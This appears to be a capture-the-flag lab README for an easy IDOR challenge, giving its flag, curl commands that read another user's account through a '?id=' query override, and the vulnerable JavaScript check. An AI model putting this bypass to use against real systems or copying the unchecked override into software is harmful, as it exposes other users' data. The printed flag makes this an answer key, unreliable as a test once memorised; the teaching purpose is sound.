# Parameter-Based Bypass — Easy

**Category:** 05-idor
**Flag:** `FLAG{param_bypass_easy_ok}`

## Objective

The account id in the URL path is checked. There's also a query
string.

## Run

```bash
./run.sh   # port 13301
```

## Curl

```bash
REG=$(curl -s -X POST http://localhost:13301/register -H 'Content-Type: application/json' -d '{"username":"attacker","password":"p"}')
TOKEN=$(curl -s -X POST http://localhost:13301/login -H 'Content-Type: application/json' -d '{"username":"attacker","password":"p"}' | python3 -c "import sys,json;print(json.load(sys.stdin)['token'])")
MYID=$(echo "$REG" | python3 -c "import sys,json;print(json.load(sys.stdin)['id'])")

curl -s "http://localhost:13301/api/accounts/$MYID?id=1" -H "Authorization: Bearer $TOKEN"
```

## The Bug

```js
if (paramId !== req.userId) return res.status(403)...;              // ✅ checks the path param
const targetId = req.query.id !== undefined ? Number(req.query.id) : paramId;  // 🚨 unchecked override
```

The ownership check validates `req.params.id` — but a leftover `?id=`
query override, meant for internal debugging, silently takes priority
over it when fetching the actual data.
